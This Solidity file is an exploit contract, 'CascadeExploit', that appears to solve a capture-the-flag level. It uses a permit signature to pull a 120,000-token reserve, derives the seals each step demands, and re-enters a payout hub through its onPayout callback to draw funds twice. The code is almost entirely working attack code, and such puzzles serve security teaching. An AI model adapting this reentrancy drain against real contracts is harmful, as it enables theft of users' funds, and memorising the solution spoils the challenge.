// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

interface ILevel {
    function enroll() external returns (bool);
    function setActiveActor(address actor) external returns (bool);
    function isSolved() external view returns (bool);
    function asset() external view returns (address);
    function ledger() external view returns (address);
    function payout() external view returns (address);
    function router() external view returns (address);
}

interface IAssetToken {
    function computePermitDigest(
        address permitOwner,
        address spender,
        uint256 value,
        uint256 deadline,
        uint256 salt
    ) external view returns (bytes32);
}

interface IBalanceLedger {
    function setPolicyBand(
        bytes32 bandId,
        uint64 lower,
        uint64 upper,
        uint16 haircutBps,
        bool enabled
    ) external;
    function setOpsMemo(bytes32 memoHash) external;
    function addFlowJournal(uint256 amount, uint8 bucket) external;
    function castEpochWeight(uint256 epoch, uint256 weight) external;
    function tuneHarbor(
        bytes32 bandId,
        uint8 bucket,
        uint256 epoch
    ) external returns (bytes32);
    function sketchHarbor(bytes32 intentNote) external returns (bytes32);
    function bottleHarbor(bytes32 sealNote) external returns (bytes32);
    function castHarbor(
        uint256 statedAmount,
        uint256 deadline,
        uint256 salt,
        bytes32 intentSeal,
        uint8 v,
        bytes32 r,
        bytes32 s
    ) external returns (bytes32);
    function uncorkHarbor(bytes32 planId) external;
    function lastCommittedIntentSealByAccount(
        address account
    ) external view returns (bytes32);
    function lastCommittedRouteDigestByAccount(
        address account
    ) external view returns (bytes32);
    function netReceivedByAccount(address account) external view returns (uint256);
    function syntheticHealthScore(address account) external view returns (uint256);
    function opsMemoByAccount(address account) external view returns (bytes32);
}

interface IWorkflowRouter {
    function taskById(
        bytes32 taskId
    )
        external
        view
        returns (
            address account,
            uint256 notional,
            uint256 leverageBps,
            bool open,
            uint64 openedAt
        );
    function openAnchorByTaskId(bytes32 taskId) external view returns (bytes32);
    function latestBellByOperator(address operator) external view returns (bytes32);
    function latestCurtainByAccount(address account) external view returns (bytes32);
    function latestWaxByAccount(address account) external view returns (bytes32);
    function murmurByAccount(address account) external view returns (uint256);
    function ringBell(bytes32 digest) external;
    function raiseCurtain(
        bytes32 taskId,
        uint256 notional,
        uint256 leverageBps,
        bytes32 reserveSeal
    ) external;
    function sketchCurtain(
        bytes32 taskId,
        bytes32 closeNote
    ) external returns (bytes32);
    function waxCurtain(
        bytes32 taskId,
        bytes32 closeSealNote
    ) external returns (bytes32);
    function foldCurtain(
        bytes32 taskId,
        uint256 pnlDelta,
        bytes32 closeDigest,
        bytes32 closeSeal
    ) external;
}

interface IPayoutHub {
    function quotaSyncPlanByAccount(
        address account
    )
        external
        view
        returns (
            uint256 statedCredit,
            bytes32 context,
            bytes32 ticket,
            bytes32 reserveSeal,
            bytes32 taskSeal,
            bool armed
        );
    function lanternByAccount(address account) external view returns (uint256);
    function sootByAccount(address account) external view returns (uint256);
    function glowByAccount(address account) external view returns (uint256);
    function pulseByOperator(address account) external view returns (uint256);
    function staticByOperator(address account) external view returns (uint256);
    function hushByBatch(bytes32 batchId) external view returns (uint256);
    function lightVenue(bytes32 venueId, bool enabled) external;
    function tapPulse(uint256 latencyMs) external;
    function stirBatch(
        bytes32 batchId,
        address[] calldata accounts,
        uint256[] calldata values
    ) external;
    function tuneChoir(
        address account,
        bytes32 context,
        bytes32 taskDigest,
        bytes32 reserveSeal,
        bytes32 taskSeal
    ) external returns (bytes32);
    function braidChoir(bytes32 note) external returns (bytes32);
    function pourChoir(
        address account,
        bytes32 ticket,
        bytes32 threadDigest
    ) external returns (uint256);
    function wakeLantern(
        uint256 amount,
        bytes calldata callbackData,
        bytes32 quotaThreadDigest
    ) external returns (bytes32);
    function chalkLantern(
        bytes32 venueId,
        bytes32 batchId,
        bytes32 laneHash,
        bytes32 payoutTicket,
        bytes32 taskSeal
    ) external returns (bytes32);
    function waxLantern(bytes32 note) external returns (bytes32);
    function drawLantern(
        bytes32 ticket,
        bytes32 releaseSeal,
        bytes32 callbackWindowSeal
    ) external;
}

interface IPayoutHook {
    function onPayout(uint256 amount, bytes calldata data) external;
}

contract CascadeExploit is IPayoutHook {
    uint256 internal constant RESERVE_PULL = 120_000 ether;
    uint8 internal constant FLOW_BUCKET = 7;
    uint256 internal constant FLOW_EPOCH = 77;

    ILevel public immutable level;
    IAssetToken public immutable asset;
    IBalanceLedger public immutable ledger;
    IPayoutHub public immutable payout;
    IWorkflowRouter public immutable router;

    bytes32 public quotaThreadDigest;
    bytes32 public taskSeal;
    bytes32 public venueId;
    bytes32 public batchId;
    uint256 public innerAmount;
    bool internal nested;

    constructor(address level_) {
        level = ILevel(level_);
        asset = IAssetToken(ILevel(level_).asset());
        ledger = IBalanceLedger(ILevel(level_).ledger());
        payout = IPayoutHub(ILevel(level_).payout());
        router = IWorkflowRouter(ILevel(level_).router());
    }

    function execute(
        uint256 deadline,
        uint256 salt,
        uint8 v,
        bytes32 r,
        bytes32 s
    ) external {
        bytes32 bandId = keccak256("cascade-band");
        bytes32 taskId = keccak256("cascade-task");
        bytes32 bellDigest = keccak256("cascade-bell");
        bytes32 closeNote = keccak256("cascade-close-note");
        bytes32 intentNote = keccak256("cascade-intent-note");
        bytes32 sealNote = keccak256("cascade-intent-seal-note");

        ledger.setPolicyBand(bandId, 0, type(uint64).max, 0, true);
        ledger.setOpsMemo(keccak256("cascade-ops-memo"));
        ledger.addFlowJournal(1, FLOW_BUCKET);
        ledger.castEpochWeight(FLOW_EPOCH, 1);
        ledger.tuneHarbor(bandId, FLOW_BUCKET, FLOW_EPOCH);

        ledger.sketchHarbor(intentNote);
        bytes32 reserveSeal = ledger.bottleHarbor(sealNote);
        bytes32 planId = ledger.castHarbor(
            RESERVE_PULL,
            deadline,
            salt,
            reserveSeal,
            v,
            r,
            s
        );
        ledger.uncorkHarbor(planId);

        reserveSeal = ledger.lastCommittedIntentSealByAccount(address(this));

        router.ringBell(bellDigest);
        router.raiseCurtain(taskId, 1, 1, reserveSeal);
        bytes32 closeDigest = router.sketchCurtain(taskId, closeNote);
        taskSeal = router.waxCurtain(
            taskId,
            deriveCloseSealNote(taskId, closeDigest)
        );
        router.foldCurtain(taskId, 1, closeDigest, taskSeal);

        bytes32 context = deriveQuotaContext(address(this));
        bytes32 quotaTicket = payout.tuneChoir(
            address(this),
            context,
            router.latestCurtainByAccount(address(this)),
            reserveSeal,
            taskSeal
        );

        quotaThreadDigest = payout.braidChoir(deriveQuotaThreadNote(address(this)));
        uint256 quota = payout.pourChoir(
            address(this),
            quotaTicket,
            quotaThreadDigest
        );

        venueId = keccak256("cascade-venue");
        batchId = keccak256("cascade-batch");
        payout.lightVenue(venueId, true);
        payout.tapPulse(1);

        address[] memory accounts = new address[](1);
        accounts[0] = address(this);
        uint256[] memory values = new uint256[](1);
        values[0] = 1;
        payout.stirBatch(batchId, accounts, values);

        innerAmount = quota;
        nested = false;
        _armAndDraw(quota);
    }

    function onPayout(uint256, bytes calldata) external {
        require(msg.sender == address(payout), "only payout");
        if (nested) return;
        nested = true;
        _armAndDraw(innerAmount);
    }

    function permitDigest(
        uint256 deadline,
        uint256 salt
    ) external view returns (bytes32) {
        return
            asset.computePermitDigest(
                address(level),
                address(ledger),
                RESERVE_PULL,
                deadline,
                salt
            );
    }

    function deriveQuotaContext(address account) public view returns (bytes32) {
        bytes32 routeDigest = keccak256(
            abi.encodePacked(
                ledger.lastCommittedRouteDigestByAccount(account),
                router.latestBellByOperator(account),
                router.latestCurtainByAccount(account)
            )
        );
        bytes32 scoreDigest = keccak256(
            abi.encodePacked(
                router.murmurByAccount(account),
                ledger.syntheticHealthScore(account),
                ledger.opsMemoByAccount(account)
            )
        );

        return
            keccak256(
                abi.encodePacked(
                    "cascade-quota-context",
                    block.chainid,
                    address(payout),
                    account,
                    routeDigest,
                    scoreDigest
                )
            );
    }

    function deriveQuotaThreadNote(
        address account
    ) public view returns (bytes32 note) {
        (
            uint256 statedCredit,
            bytes32 context,
            bytes32 ticket,
            bytes32 reserveSeal,
            bytes32 taskSeal_,
            bool armed
        ) = payout.quotaSyncPlanByAccount(account);
        armed;

        bytes32 routeDigest = keccak256(
            abi.encodePacked(
                ledger.lastCommittedRouteDigestByAccount(account),
                context,
                reserveSeal
            )
        );
        bytes32 routerDigest = keccak256(
            abi.encodePacked(
                router.latestBellByOperator(account),
                router.latestCurtainByAccount(account),
                taskSeal_,
                router.murmurByAccount(account)
            )
        );
        bytes32 balanceDigest = keccak256(
            abi.encodePacked(
                statedCredit,
                reserveSeal,
                taskSeal_,
                payout.lanternByAccount(account),
                payout.sootByAccount(account),
                payout.glowByAccount(account)
            )
        );

        note = keccak256(
            abi.encodePacked(
                "cascade-quota-thread-note",
                block.chainid,
                address(payout),
                account,
                ticket,
                routeDigest,
                routerDigest,
                balanceDigest
            )
        );
    }

    function derivePayoutLaneHash(
        address account,
        bytes32 venueId_,
        bytes32 batchId_
    ) public view returns (bytes32) {
        bytes32 venueDigest = keccak256(
            abi.encodePacked(
                venueId_,
                batchId_,
                payout.pulseByOperator(account),
                payout.hushByBatch(batchId_),
                payout.staticByOperator(account)
            )
        );
        bytes32 balanceDigest = keccak256(
            abi.encodePacked(
                payout.lanternByAccount(account),
                payout.sootByAccount(account),
                payout.glowByAccount(account),
                ledger.netReceivedByAccount(account),
                router.murmurByAccount(account),
                router.latestBellByOperator(account)
            )
        );

        return
            keccak256(
                abi.encodePacked(
                    "cascade-payout-lane",
                    block.chainid,
                    address(payout),
                    account,
                    venueDigest,
                    balanceDigest
                )
            );
    }

    function deriveCloseSealNote(
        bytes32 taskId,
        bytes32 closeDigest
    ) public view returns (bytes32) {
        (, uint256 notional, uint256 leverageBps, , ) = router.taskById(taskId);

        return
            keccak256(
                abi.encodePacked(
                    "cascade-task-close-seal-note",
                    block.chainid,
                    address(router),
                    address(this),
                    taskId,
                    router.openAnchorByTaskId(taskId),
                    closeDigest,
                    router.latestBellByOperator(address(this)),
                    router.murmurByAccount(address(this)),
                    notional,
                    leverageBps,
                    ledger.lastCommittedIntentSealByAccount(address(this))
                )
            );
    }

    function _armAndDraw(uint256 amount) internal {
        bytes memory callbackData = "";
        bytes32 payoutTicket = payout.wakeLantern(
            amount,
            callbackData,
            quotaThreadDigest
        );
        bytes32 laneHash = derivePayoutLaneHash(address(this), venueId, batchId);
        bytes32 releaseTicket = payout.chalkLantern(
            venueId,
            batchId,
            laneHash,
            payoutTicket,
            taskSeal
        );
        bytes32 releaseNote = _derivePayoutReleaseNote(
            releaseTicket,
            venueId,
            batchId,
            laneHash,
            taskSeal,
            payoutTicket,
            amount,
            callbackData,
            quotaThreadDigest
        );
        bytes32 releaseSeal = payout.waxLantern(releaseNote);
        bytes32 callbackWindowSeal = keccak256(
            abi.encodePacked(
                "cascade-callback-window",
                block.chainid,
                address(payout),
                address(this),
                payoutTicket,
                quotaThreadDigest,
                taskSeal,
                ledger.lastCommittedIntentSealByAccount(address(this)),
                releaseSeal
            )
        );

        payout.drawLantern(releaseTicket, releaseSeal, callbackWindowSeal);
    }

    function _derivePayoutReleaseNote(
        bytes32 releaseTicket,
        bytes32 venueId_,
        bytes32 batchId_,
        bytes32 laneHash,
        bytes32 taskSeal_,
        bytes32 payoutTicket,
        uint256 amount,
        bytes memory callbackData,
        bytes32 quotaThreadDigest_
    ) internal view returns (bytes32) {
        bytes32 payoutDigest = keccak256(
            abi.encodePacked(
                payoutTicket,
                amount,
                keccak256(callbackData),
                quotaThreadDigest_
            )
        );
        bytes32 releaseDigest = keccak256(
            abi.encodePacked(
                releaseTicket,
                venueId_,
                batchId_,
                laneHash,
                taskSeal_
            )
        );
        bytes32 accountDigest = keccak256(
            abi.encodePacked(
                quotaThreadDigest_,
                payout.lanternByAccount(address(this)),
                payout.sootByAccount(address(this)),
                payout.glowByAccount(address(this)),
                ledger.netReceivedByAccount(address(this)),
                router.murmurByAccount(address(this)),
                router.latestBellByOperator(address(this))
            )
        );

        return
            keccak256(
                abi.encodePacked(
                    "cascade-payout-release-note",
                    block.chainid,
                    address(payout),
                    address(this),
                    payoutDigest,
                    releaseDigest,
                    accountDigest
                )
            );
    }
}
